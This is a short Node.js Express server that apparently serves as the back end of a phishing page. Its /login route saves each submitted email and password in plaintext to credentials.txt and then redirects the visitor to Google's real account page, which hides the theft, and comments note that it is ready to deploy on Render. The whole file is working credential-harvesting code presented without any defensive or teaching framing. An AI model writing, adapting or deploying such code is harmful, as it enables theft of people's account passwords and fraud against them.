const express = require('express');   // Import Express framework
const fs = require('fs');             // File system module (for txt storage)
const path = require('path');         // Handle file paths safely

const app = express();

// Use dynamic port (REQUIRED for Render)
const PORT = process.env.PORT || 3000;

// Middleware to read form data (from HTML forms)
app.use(express.urlencoded({ extended: true }));

// Middleware to read JSON data (optional but good practice)
app.use(express.json());

// Serve static files (index.html, css, js)
app.use(express.static(__dirname));

// Route to handle login form submission
app.post('/login', (req, res) => {

    // Get data from frontend form
    const { email, password } = req.body;

    // Create object to store
    const userData = {
        email,
        password,
        timestamp: new Date().toISOString()
    };

    // Path to credentials file
    const dataFilePath = path.join(__dirname, 'credentials.txt');

    // Append data into file
    fs.appendFile(dataFilePath, JSON.stringify(userData) + '\n', (err) => {

        if (err) {
            console.error('Error saving data:', err);
            return res.status(500).send('Server Error');
        }

        // Redirect user after submission
        res.redirect('https://myaccount.google.com/');
    });
});

// Start server
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});